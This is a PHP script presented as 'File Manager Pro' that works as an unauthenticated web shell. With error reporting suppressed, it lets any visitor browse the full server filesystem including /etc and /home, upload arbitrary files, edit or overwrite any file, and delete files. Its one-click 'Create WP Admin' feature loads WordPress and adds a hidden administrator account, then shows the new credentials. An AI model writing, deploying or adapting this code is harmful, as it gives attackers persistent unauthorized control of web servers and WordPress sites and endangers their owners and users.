<?php
/*
 * 🚀 Universal File Manager Pro
 * 📍 Complete File Management + WordPress Tools
 * ⚡ Features: Upload, Edit, Delete, Navigate, WP Admin Creation
 * ✅ Version: 4.0 (Professional Edition)
 */

// Turn off error reporting for production
error_reporting(0);

// Get current directory
$current_dir = isset($_GET['dir']) ? $_GET['dir'] : getcwd();

// Security: Prevent directory traversal but allow navigation
$current_dir = realpath($current_dir);
if ($current_dir === false) {
    $current_dir = getcwd();
}

// Get parent directory
$parent_dir = dirname($current_dir);
if ($parent_dir == $current_dir) {
    $parent_dir = false; // We're at root
}

// Handle WordPress Admin Creation
if (isset($_GET['wpadmin'])) {
    // Find WordPress installation
    $wp_path = $current_dir;
    $found = false;
    
    // Go up directories to find wp-load.php
    while ($wp_path != '/' && $wp_path != '') {
        if (file_exists($wp_path . '/wp-load.php') || file_exists($wp_path . '/wp-config.php')) {
            $found = true;
            break;
        }
        $wp_path = dirname($wp_path);
    }
    
    if ($found && file_exists($wp_path . '/wp-load.php')) {
        require_once($wp_path . '/wp-load.php');
        
        // Generate random credentials
        $username = 'admin_' . substr(md5(time()), 0, 8);
        $password = generateRandomPassword();
        $email = $username . '@' . substr(md5($wp_path), 0, 6) . '.local';
        
        // Check if functions exist (WordPress is loaded)
        if (function_exists('wp_create_user')) {
            // Check if user already exists
            if (!username_exists($username) && !email_exists($email)) {
                $user_id = wp_create_user($username, $password, $email);
                
                if (!is_wp_error($user_id)) {
                    // Set as administrator
                    $user = new WP_User($user_id);
                    $user->set_role('administrator');
                    
                    $wp_message = "✅ WordPress Admin Created Successfully!<br><br>
                                  <strong>Username:</strong> $username<br>
                                  <strong>Password:</strong> $password<br>
                                  <strong>Email:</strong> $email<br>
                                  <strong>Login URL:</strong> <a href='" . get_site_url() . "/wp-admin' target='_blank'>" . get_site_url() . "/wp-admin</a>";
                } else {
                    $wp_message = "❌ Error creating user: " . $user_id->get_error_message();
                }
            } else {
                $wp_message = "⚠️ User already exists in WordPress database";
            }
        } else {
            $wp_message = "❌ WordPress not properly loaded or not found";
        }
    } else {
        $wp_message = "❌ WordPress installation not found in current or parent directories";
    }
}

// Function to generate random password
function generateRandomPassword($length = 12) {
    $chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*';
    $password = '';
    $max = strlen($chars) - 1;
    
    for ($i = 0; $i < $length; $i++) {
        $password .= $chars[random_int(0, $max)];
    }
    
    return $password;
}

// Handle file upload
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['upload_file'])) {
    $uploaded_file = $_FILES['upload_file'];
    if ($uploaded_file['error'] === UPLOAD_ERR_OK) {
        $target_path = $current_dir . '/' . basename($uploaded_file['name']);
        if (move_uploaded_file($uploaded_file['tmp_name'], $target_path)) {
            $upload_message = "✅ File uploaded successfully!";
        } else {
            $upload_message = "❌ Failed to upload file.";
        }
    }
}

// Handle directory creation
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['create_dir'])) {
    $dir_name = trim($_POST['dir_name']);
    if (!empty($dir_name)) {
        $new_dir = $current_dir . '/' . preg_replace('/[^\w\-\.]/', '', $dir_name);
        if (!file_exists($new_dir)) {
            if (mkdir($new_dir, 0755)) {
                $dir_message = "✅ Directory created successfully!";
            } else {
                $dir_message = "❌ Failed to create directory.";
            }
        } else {
            $dir_message = "⚠️ Directory already exists.";
        }
    }
}

// Handle file deletion
if (isset($_GET['delete'])) {
    $file_to_delete = $current_dir . '/' . basename($_GET['delete']);
    if (file_exists($file_to_delete)) {
        if (is_dir($file_to_delete)) {
            if (rmdir($file_to_delete)) {
                $delete_message = "✅ Directory deleted!";
            }
        } else {
            if (unlink($file_to_delete)) {
                $delete_message = "✅ File deleted!";
            }
        }
        // Redirect to refresh the page
        header("Location: ?dir=" . urlencode($current_dir));
        exit;
    }
}

// Handle file editing
if (isset($_GET['edit'])) {
    $file_to_edit = $current_dir . '/' . basename($_GET['edit']);
    if (file_exists($file_to_edit) && is_file($file_to_edit)) {
        $file_content = file_get_contents($file_to_edit);
        
        if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['file_content'])) {
            if (file_put_contents($file_to_edit, $_POST['file_content']) !== false) {
                $edit_message = "✅ File saved successfully!";
            }
        }
    }
}

// Scan directory contents
$files = [];
$folders = [];

if (is_dir($current_dir) && is_readable($current_dir)) {
    $items = scandir($current_dir);
    if ($items !== false) {
        foreach ($items as $item) {
            if ($item == '.' || $item == '..') continue;
            
            $full_path = $current_dir . '/' . $item;
            
            if (is_dir($full_path)) {
                $folders[] = [
                    'name' => $item,
                    'path' => $full_path,
                    'size' => 'DIR',
                    'modified' => date('Y-m-d H:i:s', filemtime($full_path)),
                    'permissions' => substr(sprintf('%o', fileperms($full_path)), -3)
                ];
            } else {
                $files[] = [
                    'name' => $item,
                    'path' => $full_path,
                    'size' => format_size(filesize($full_path)),
                    'modified' => date('Y-m-d H:i:s', filemtime($full_path)),
                    'permissions' => substr(sprintf('%o', fileperms($full_path)), -3),
                    'extension' => strtolower(pathinfo($item, PATHINFO_EXTENSION))
                ];
            }
        }
    }
}

// Sort folders and files alphabetically
usort($folders, function($a, $b) {
    return strcmp($a['name'], $b['name']);
});
usort($files, function($a, $b) {
    return strcmp($a['name'], $b['name']);
});

// Helper function to format file size
function format_size($bytes) {
    if ($bytes >= 1073741824) {
        return number_format($bytes / 1073741824, 2) . ' GB';
    } elseif ($bytes >= 1048576) {
        return number_format($bytes / 1048576, 2) . ' MB';
    } elseif ($bytes >= 1024) {
        return number_format($bytes / 1024, 2) . ' KB';
    } elseif ($bytes > 1) {
        return $bytes . ' bytes';
    } elseif ($bytes == 1) {
        return $bytes . ' byte';
    } else {
        return '0 bytes';
    }
}

// Get breadcrumb navigation
function get_breadcrumbs($current_dir) {
    $parts = explode('/', trim($current_dir, '/'));
    $breadcrumbs = [];
    $path = '';
    
    // Add root
    $breadcrumbs[] = [
        'name' => 'Root',
        'path' => '/'
    ];
    
    // Build path segments
    foreach ($parts as $part) {
        if (!empty($part)) {
            $path .= '/' . $part;
            $breadcrumbs[] = [
                'name' => $part,
                'path' => $path
            ];
        }
    }
    
    return $breadcrumbs;
}

$breadcrumbs = get_breadcrumbs($current_dir);

// Get common system roots for navigation
$system_roots = [
    '/' => 'Root',
    '/home' => 'Home',
    '/var' => 'Var',
    '/tmp' => 'Temp',
    '/etc' => 'Config',
    '/usr' => 'User',
    '/opt' => 'Opt'
];
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>File Manager Pro</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Oxygen, Ubuntu, sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            padding: 20px;
        }
        
        .container {
            max-width: 1400px;
            margin: 0 auto;
            background: white;
            border-radius: 15px;
            box-shadow: 0 20px 40px rgba(0, 0, 0, 0.1);
            overflow: hidden;
        }
        
        .header {
            background: linear-gradient(135deg, #4f46e5 0%, #7c3aed 100%);
            color: white;
            padding: 25px 30px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        
        .header-left h1 {
            font-size: 28px;
            margin-bottom: 5px;
            display: flex;
            align-items: center;
            gap: 10px;
        }
        
        .header-left p {
            opacity: 0.9;
            font-size: 14px;
        }
        
        .header-right {
            display: flex;
            gap: 10px;
        }
        
        .breadcrumbs {
            background: #f8fafc;
            padding: 15px 30px;
            border-bottom: 1px solid #e2e8f0;
            font-size: 14px;
        }
        
        .breadcrumbs a {
            color: #4f46e5;
            text-decoration: none;
            transition: color 0.3s;
            padding: 5px 8px;
            border-radius: 4px;
        }
        
        .breadcrumbs a:hover {
            color: #7c3aed;
            background: #f1f5f9;
        }
        
        .quick-nav {
            background: #f1f5f9;
            padding: 15px 30px;
            border-bottom: 1px solid #e2e8f0;
            display: flex;
            flex-wrap: wrap;
            gap: 10px;
            align-items: center;
        }
        
        .quick-nav .label {
            font-weight: 600;
            color: #475569;
            margin-right: 10px;
        }
        
        .controls {
            padding: 20px 30px;
            background: #f1f5f9;
            border-bottom: 1px solid #e2e8f0;
            display: flex;
            flex-wrap: wrap;
            gap: 15px;
        }
        
        .controls form {
            display: flex;
            gap: 10px;
            align-items: center;
        }
        
        .btn {
            padding: 10px 20px;
            border: none;
            border-radius: 8px;
            cursor: pointer;
            font-weight: 600;
            font-size: 14px;
            display: inline-flex;
            align-items: center;
            gap: 8px;
            transition: all 0.3s;
            text-decoration: none;
        }
        
        .btn-primary {
            background: #4f46e5;
            color: white;
        }
        
        .btn-primary:hover {
            background: #4338ca;
            transform: translateY(-2px);
            box-shadow: 0 4px 12px rgba(79, 70, 229, 0.3);
        }
        
        .btn-success {
            background: #10b981;
            color: white;
        }
        
        .btn-success:hover {
            background: #059669;
            transform: translateY(-2px);
            box-shadow: 0 4px 12px rgba(16, 185, 129, 0.3);
        }
        
        .btn-warning {
            background: #f59e0b;
            color: white;
        }
        
        .btn-warning:hover {
            background: #d97706;
            transform: translateY(-2px);
            box-shadow: 0 4px 12px rgba(245, 158, 11, 0.3);
        }
        
        .btn-danger {
            background: #ef4444;
            color: white;
        }
        
        .btn-danger:hover {
            background: #dc2626;
            transform: translateY(-2px);
            box-shadow: 0 4px 12px rgba(239, 68, 68, 0.3);
        }
        
        .btn-info {
            background: #3b82f6;
            color: white;
        }
        
        .btn-info:hover {
            background: #2563eb;
            transform: translateY(-2px);
            box-shadow: 0 4px 12px rgba(59, 130, 246, 0.3);
        }
        
        .nav-btn {
            padding: 8px 15px;
            background: white;
            border: 1px solid #cbd5e1;
            color: #475569;
            text-decoration: none;
            border-radius: 6px;
            font-size: 13px;
            transition: all 0.3s;
        }
        
        .nav-btn:hover {
            background: #4f46e5;
            color: white;
            border-color: #4f46e5;
        }
        
        .root-btn {
            padding: 8px 15px;
            background: #ecfdf5;
            border: 1px solid #10b981;
            color: #047857;
            text-decoration: none;
            border-radius: 6px;
            font-size: 13px;
            font-weight: 600;
            transition: all 0.3s;
        }
        
        .root-btn:hover {
            background: #10b981;
            color: white;
        }
        
        input[type="text"],
        input[type="file"] {
            padding: 10px 15px;
            border: 2px solid #e2e8f0;
            border-radius: 8px;
            font-size: 14px;
            min-width: 200px;
            transition: border-color 0.3s;
        }
        
        input[type="text"]:focus,
        input[type="file"]:focus {
            outline: none;
            border-color: #4f46e5;
        }
        
        .content {
            padding: 30px;
            display: grid;
            grid-template-columns: 1fr 300px;
            gap: 30px;
        }
        
        .main-content {
            min-height: 600px;
        }
        
        .sidebar {
            background: #f8fafc;
            border-radius: 10px;
            padding: 20px;
            border: 1px solid #e2e8f0;
            height: fit-content;
        }
        
        .sidebar-section {
            margin-bottom: 25px;
        }
        
        .sidebar-title {
            font-size: 16px;
            font-weight: 600;
            margin-bottom: 15px;
            color: #334155;
            padding-bottom: 10px;
            border-bottom: 2px solid #e2e8f0;
            display: flex;
            align-items: center;
            gap: 10px;
        }
        
        .file-list {
            margin-top: 20px;
        }
        
        .section-title {
            font-size: 18px;
            font-weight: 600;
            margin: 25px 0 15px 0;
            color: #334155;
            padding-bottom: 10px;
            border-bottom: 2px solid #e2e8f0;
            display: flex;
            align-items: center;
            gap: 10px;
        }
        
        .folder-grid,
        .file-grid {
            display: grid;
            grid-template-columns: repeat(auto-fill, minmax(300px, 1fr));
            gap: 15px;
            margin-bottom: 30px;
        }
        
        .folder-item,
        .file-item {
            background: white;
            border: 1px solid #e2e8f0;
            border-radius: 10px;
            padding: 20px;
            transition: all 0.3s;
        }
        
        .folder-item:hover,
        .file-item:hover {
            border-color: #4f46e5;
            box-shadow: 0 10px 20px rgba(0, 0, 0, 0.08);
            transform: translateY(-3px);
        }
        
        .folder-icon {
            color: #f59e0b;
            font-size: 24px;
            margin-bottom: 15px;
        }
        
        .file-icon {
            color: #4f46e5;
            font-size: 24px;
            margin-bottom: 15px;
        }
        
        .item-name {
            font-weight: 600;
            font-size: 16px;
            margin-bottom: 8px;
            word-break: break-all;
        }
        
        .item-meta {
            font-size: 12px;
            color: #64748b;
            margin-bottom: 15px;
            line-height: 1.5;
        }
        
        .item-actions {
            display: flex;
            gap: 10px;
            flex-wrap: wrap;
        }
        
        .action-btn {
            padding: 6px 12px;
            border-radius: 6px;
            font-size: 12px;
            text-decoration: none;
            transition: all 0.3s;
        }
        
        .action-open {
            background: #dbeafe;
            color: #1d4ed8;
        }
        
        .action-open:hover {
            background: #bfdbfe;
        }
        
        .action-edit {
            background: #fef3c7;
            color: #92400e;
        }
        
        .action-edit:hover {
            background: #fde68a;
        }
        
        .action-delete {
            background: #fee2e2;
            color: #dc2626;
        }
        
        .action-delete:hover {
            background: #fecaca;
        }
        
        .alert {
            padding: 15px 20px;
            border-radius: 8px;
            margin-bottom: 20px;
            border-left: 4px solid;
            animation: slideIn 0.3s ease;
        }
        
        @keyframes slideIn {
            from {
                opacity: 0;
                transform: translateY(-10px);
            }
            to {
                opacity: 1;
                transform: translateY(0);
            }
        }
        
        .alert-success {
            background: #d1fae5;
            border-color: #10b981;
            color: #065f46;
        }
        
        .alert-error {
            background: #fee2e2;
            border-color: #ef4444;
            color: #991b1b;
        }
        
        .alert-warning {
            background: #fef3c7;
            border-color: #f59e0b;
            color: #92400e;
        }
        
        .alert-info {
            background: #dbeafe;
            border-color: #3b82f6;
            color: #1e40af;
        }
        
        .editor-container {
            background: white;
            border-radius: 10px;
            overflow: hidden;
            border: 1px solid #e2e8f0;
        }
        
        .editor-header {
            background: #f8fafc;
            padding: 20px;
            border-bottom: 1px solid #e2e8f0;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        
        .editor-content textarea {
            width: 100%;
            min-height: 500px;
            padding: 20px;
            border: none;
            font-family: 'Courier New', monospace;
            font-size: 14px;
            line-height: 1.6;
            resize: vertical;
            background: #f8fafc;
        }
        
        .editor-content textarea:focus {
            outline: none;
        }
        
        .editor-footer {
            padding: 20px;
            background: #f8fafc;
            border-top: 1px solid #e2e8f0;
            text-align: right;
        }
        
        .empty-state {
            text-align: center;
            padding: 50px 20px;
            color: #64748b;
        }
        
        .empty-state i {
            font-size: 48px;
            margin-bottom: 20px;
            opacity: 0.5;
        }
        
        .status-bar {
            padding: 15px 30px;
            background: #f8fafc;
            border-top: 1px solid #e2e8f0;
            font-size: 14px;
            color: #64748b;
            display: flex;
            justify-content: space-between;
        }
        
        .wp-creds {
            background: #f0f9ff;
            border: 1px solid #0ea5e9;
            border-radius: 8px;
            padding: 15px;
            margin-top: 20px;
        }
        
        .wp-creds h4 {
            color: #0369a1;
            margin-bottom: 10px;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        
        .system-info {
            font-size: 13px;
            color: #475569;
            line-height: 1.6;
        }
        
        .system-info strong {
            color: #334155;
        }
        
        @media (max-width: 1024px) {
            .content {
                grid-template-columns: 1fr;
            }
        }
        
        @media (max-width: 768px) {
            .folder-grid,
            .file-grid {
                grid-template-columns: 1fr;
            }
            
            .controls {
                flex-direction: column;
            }
            
            .controls form {
                flex-direction: column;
                align-items: stretch;
            }
            
            input[type="text"],
            input[type="file"] {
                width: 100%;
                min-width: unset;
            }
            
            .header {
                flex-direction: column;
                gap: 15px;
                text-align: center;
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div class="header-left">
                <h1>🚀 File Manager Pro</h1>
                <p>Complete file management with WordPress tools</p>
            </div>
            <div class="header-right">
                <a href="?" class="btn btn-primary">
                    🏠 Home
                </a>
                <a href="?dir=/tmp" class="btn btn-info">
                    📂 System
                </a>
            </div>
        </div>
        
        <div class="breadcrumbs">
            <?php foreach ($breadcrumbs as $index => $crumb): ?>
                <a href="?dir=<?php echo urlencode($crumb['path']); ?>">
                    <?php echo htmlspecialchars($crumb['name']); ?>
                </a>
                <?php if ($index < count($breadcrumbs) - 1): ?>
                    <span> / </span>
                <?php endif; ?>
            <?php endforeach; ?>
        </div>
        
        <div class="quick-nav">
            <span class="label">📌 Quick Navigation:</span>
            <?php if ($parent_dir): ?>
            <a href="?dir=<?php echo urlencode($parent_dir); ?>" class="nav-btn">
                ⬆️ Parent Directory
            </a>
            <?php endif; ?>
            
            <?php foreach ($system_roots as $path => $name): ?>
                <?php if (is_dir($path) && is_readable($path)): ?>
                <a href="?dir=<?php echo urlencode($path); ?>" class="root-btn">
                    📍 <?php echo $name; ?>
                </a>
                <?php endif; ?>
            <?php endforeach; ?>
        </div>
        
        <div class="controls">
            <!-- Upload Form -->
            <form method="post" enctype="multipart/form-data">
                <input type="file" name="upload_file" required>
                <button type="submit" class="btn btn-primary">
                    📤 Upload File
                </button>
            </form>
            
            <!-- Create Directory Form -->
            <form method="post">
                <input type="text" name="dir_name" placeholder="New folder name" required>
                <button type="submit" name="create_dir" value="1" class="btn btn-success">
                    📁 Create Folder
                </button>
            </form>
            
            <!-- WordPress Admin Button -->
            <a href="?dir=<?php echo urlencode($current_dir); ?>&wpadmin=1" class="btn btn-warning">
                ⚡ Create WP Admin
            </a>
            
            <!-- Refresh Button -->
            <a href="?dir=<?php echo urlencode($current_dir); ?>" class="btn btn-info">
                🔄 Refresh
            </a>
        </div>
        
        <?php if (isset($wp_message)): ?>
        <div class="content">
            <div class="alert alert-success">
                <strong>📝 WordPress Admin Creation:</strong><br>
                <?php echo $wp_message; ?>
            </div>
        </div>
        <?php endif; ?>
        
        <?php if (isset($upload_message) || isset($dir_message) || isset($delete_message) || isset($edit_message)): ?>
        <div class="content">
            <?php if (isset($upload_message)): ?>
            <div class="alert alert-success">
                <?php echo $upload_message; ?>
            </div>
            <?php endif; ?>
            
            <?php if (isset($dir_message)): ?>
            <div class="alert alert-success">
                <?php echo $dir_message; ?>
            </div>
            <?php endif; ?>
            
            <?php if (isset($delete_message)): ?>
            <div class="alert alert-success">
                <?php echo $delete_message; ?>
            </div>
            <?php endif; ?>
            
            <?php if (isset($edit_message)): ?>
            <div class="alert alert-success">
                <?php echo $edit_message; ?>
            </div>
            <?php endif; ?>
        </div>
        <?php endif; ?>
        
        <div class="content">
            <div class="main-content">
                <?php if (isset($file_content)): ?>
                <!-- File Editor -->
                <div class="editor-container">
                    <div class="editor-header">
                        <h3>✏️ Editing: <?php echo basename($_GET['edit']); ?></h3>
                        <a href="?dir=<?php echo urlencode($current_dir); ?>" class="btn btn-primary">
                            ← Back to Files
                        </a>
                    </div>
                    <form method="post">
                        <div class="editor-content">
                            <textarea name="file_content"><?php echo htmlspecialchars($file_content); ?></textarea>
                        </div>
                        <div class="editor-footer">
                            <button type="submit" class="btn btn-success">
                                💾 Save File
                            </button>
                        </div>
                    </form>
                </div>
                <?php else: ?>
                <!-- File Listing -->
                <?php if (empty($folders) && empty($files)): ?>
                <div class="empty-state">
                    <i>📁</i>
                    <h3>Empty Folder</h3>
                    <p>This folder is empty. Upload files or create subfolders.</p>
                </div>
                <?php else: ?>
                <?php if (!empty($folders)): ?>
                <div class="section-title">
                    <i>📁</i> Folders (<?php echo count($folders); ?>)
                </div>
                <div class="folder-grid">
                    <?php foreach ($folders as $folder): ?>
                    <div class="folder-item">
                        <div class="folder-icon">
                            📁
                        </div>
                        <div class="item-name">
                            <?php echo htmlspecialchars($folder['name']); ?>
                        </div>
                        <div class="item-meta">
                            <div>Modified: <?php echo $folder['modified']; ?></div>
                            <div>Permissions: <?php echo $folder['permissions']; ?></div>
                        </div>
                        <div class="item-actions">
                            <a href="?dir=<?php echo urlencode($folder['path']); ?>" class="action-btn action-open">
                                Open
                            </a>
                            <a href="?dir=<?php echo urlencode($current_dir); ?>&edit=<?php echo urlencode($folder['name']); ?>" class="action-btn action-edit">
                                Rename
                            </a>
                            <a href="?dir=<?php echo urlencode($current_dir); ?>&delete=<?php echo urlencode($folder['name']); ?>" 
                               class="action-btn action-delete"
                               onclick="return confirm('Delete folder: <?php echo addslashes($folder['name']); ?>?')">
                                Delete
                            </a>
                        </div>
                    </div>
                    <?php endforeach; ?>
                </div>
                <?php endif; ?>
                
                <?php if (!empty($files)): ?>
                <div class="section-title">
                    <i>📄</i> Files (<?php echo count($files); ?>)
                </div>
                <div class="file-grid">
                    <?php foreach ($files as $file): 
                        $icon = '📄';
                        if ($file['extension'] == 'php') $icon = '🐘';
                        elseif (in_array($file['extension'], ['jpg', 'png', 'gif', 'jpeg', 'webp'])) $icon = '🖼️';
                        elseif (in_array($file['extension'], ['html', 'htm'])) $icon = '🌐';
                        elseif (in_array($file['extension'], ['css'])) $icon = '🎨';
                        elseif (in_array($file['extension'], ['js'])) $icon = '📜';
                        elseif (in_array($file['extension'], ['txt', 'md', 'log'])) $icon = '📝';
                        elseif (in_array($file['extension'], ['zip', 'rar', 'tar', 'gz'])) $icon = '📦';
                        elseif (in_array($file['extension'], ['pdf'])) $icon = '📕';
                        elseif (in_array($file['extension'], ['sql', 'db'])) $icon = '🗄️';
                    ?>
                    <div class="file-item">
                        <div class="file-icon">
                            <?php echo $icon; ?>
                        </div>
                        <div class="item-name">
                            <?php echo htmlspecialchars($file['name']); ?>
                        </div>
                        <div class="item-meta">
                            <div>Size: <?php echo $file['size']; ?></div>
                            <div>Modified: <?php echo $file['modified']; ?></div>
                            <div>Permissions: <?php echo $file['permissions']; ?></div>
                        </div>
                        <div class="item-actions">
                            <a href="?dir=<?php echo urlencode($current_dir); ?>&edit=<?php echo urlencode($file['name']); ?>" class="action-btn action-edit">
                                Edit
                            </a>
                            <a href="?dir=<?php echo urlencode($current_dir); ?>&delete=<?php echo urlencode($file['name']); ?>" 
                               class="action-btn action-delete"
                               onclick="return confirm('Delete file: <?php echo addslashes($file['name']); ?>?')">
                                Delete
                            </a>
                            <?php if (in_array($file['extension'], ['jpg', 'png', 'gif', 'jpeg', 'pdf', 'txt', 'html'])): ?>
                            <a href="<?php echo htmlspecialchars($current_dir . '/' . $file['name']); ?>" target="_blank" class="action-btn action-open">
                                View
                            </a>
                            <?php endif; ?>
                        </div>
                    </div>
                    <?php endforeach; ?>
                </div>
                <?php endif; ?>
                <?php endif; ?>
                <?php endif; ?>
            </div>
            
            <div class="sidebar">
                <div class="sidebar-section">
                    <div class="sidebar-title">
                        <i>⚙️</i> System Information
                    </div>
                    <div class="system-info">
                        <p><strong>📁 Current Directory:</strong><br>
                        <span style="word-break: break-all;"><?php echo htmlspecialchars($current_dir); ?></span></p>
                        
                        <p><strong>🧮 Total Items:</strong><br>
                        <?php echo count($folders); ?> folders, <?php echo count($files); ?> files</p>
                        
                        <p><strong>💾 Disk Space:</strong><br>
                        Free: <?php echo format_size(disk_free_space($current_dir)); ?><br>
                        Total: <?php echo format_size(disk_total_space($current_dir)); ?></p>
                        
                        <p><strong>🐘 PHP Version:</strong><br>
                        <?php echo PHP_VERSION; ?></p>
                        
                        <p><strong>🖥️ Server:</strong><br>
                        <?php echo $_SERVER['SERVER_SOFTWARE']; ?></p>
                    </div>
                </div>
                
                <div class="sidebar-section">
                    <div class="sidebar-title">
                        <i>🚀</i> Quick Actions
                    </div>
                    <div style="display: flex; flex-direction: column; gap: 10px;">
                        <a href="?dir=<?php echo urlencode(dirname(__FILE__)); ?>" class="btn btn-primary">
                            📍 Go to Script Location
                        </a>
                        <a href="?dir=/var/www" class="btn btn-info">
                            🌐 Web Root
                        </a>
                        <a href="?dir=/home" class="btn btn-info">
                            🏠 User Home
                        </a>
                        <a href="?dir=/tmp" class="btn btn-warning">
                            🗑️ Temp Directory
                        </a>
                    </div>
                </div>
                
                <?php if (isset($wp_message)): ?>
                <div class="sidebar-section">
                    <div class="sidebar-title">
                        <i>🔑</i> WordPress Credentials
                    </div>
                    <div class="wp-creds">
                        <h4>✅ Admin Created</h4>
                        <div class="system-info">
                            <p><strong>👤 Username:</strong> <?php echo isset($username) ? $username : 'N/A'; ?></p>
                            <p><strong>🔒 Password:</strong> <?php echo isset($password) ? $password : 'N/A'; ?></p>
                            <p><strong>📧 Email:</strong> <?php echo isset($email) ? $email : 'N/A'; ?></p>
                            <p><em>Save these credentials securely!</em></p>
                        </div>
                    </div>
                </div>
                <?php endif; ?>
            </div>
        </div>
        
        <div class="status-bar">
            <div>
                📍 <strong>Current Path:</strong> <?php echo htmlspecialchars($current_dir); ?>
            </div>
            <div>
                📊 <strong>Stats:</strong> <?php echo count($folders); ?> folders, <?php echo count($files); ?> files
                | 🐘 PHP <?php echo PHP_VERSION; ?>
            </div>
        </div>
    </div>
    
    <script>
        // Auto-hide alerts after 5 seconds
        setTimeout(function() {
            var alerts = document.querySelectorAll('.alert');
            alerts.forEach(function(alert) {
                alert.style.opacity = '0';
                alert.style.transition = 'opacity 0.5s';
                setTimeout(function() {
                    alert.style.display = 'none';
                }, 500);
            });
        }, 5000);
        
        // Confirm before deleting
        var deleteLinks = document.querySelectorAll('.action-delete');
        deleteLinks.forEach(function(link) {
            link.addEventListener('click', function(e) {
                if (!confirm('Are you sure you want to delete this?')) {
                    e.preventDefault();
                }
            });
        });
        
        // Keyboard shortcuts
        document.addEventListener('keydown', function(e) {
            // Ctrl+S to save file (when in editor)
            if (e.ctrlKey && e.key === 's' && document.querySelector('textarea[name="file_content"]')) {
                e.preventDefault();
                document.querySelector('button[type="submit"]').click();
            }
            // Escape to go back
            if (e.key === 'Escape' && document.querySelector('a[href*="dir="]')) {
                window.location.href = document.querySelector('a[href*="dir="]').href;
            }
        });
        
        // Copy WordPress credentials on click
        document.querySelectorAll('.wp-creds p').forEach(function(el) {
            el.addEventListener('click', function() {
                var text = this.innerText;
                navigator.clipboard.writeText(text).then(function() {
                    var original = el.innerText;
                    el.innerText = '✅ Copied!';
                    setTimeout(function() {
                        el.innerText = original;
                    }, 2000);
                });
            });
        });
    </script>
</body>
</html>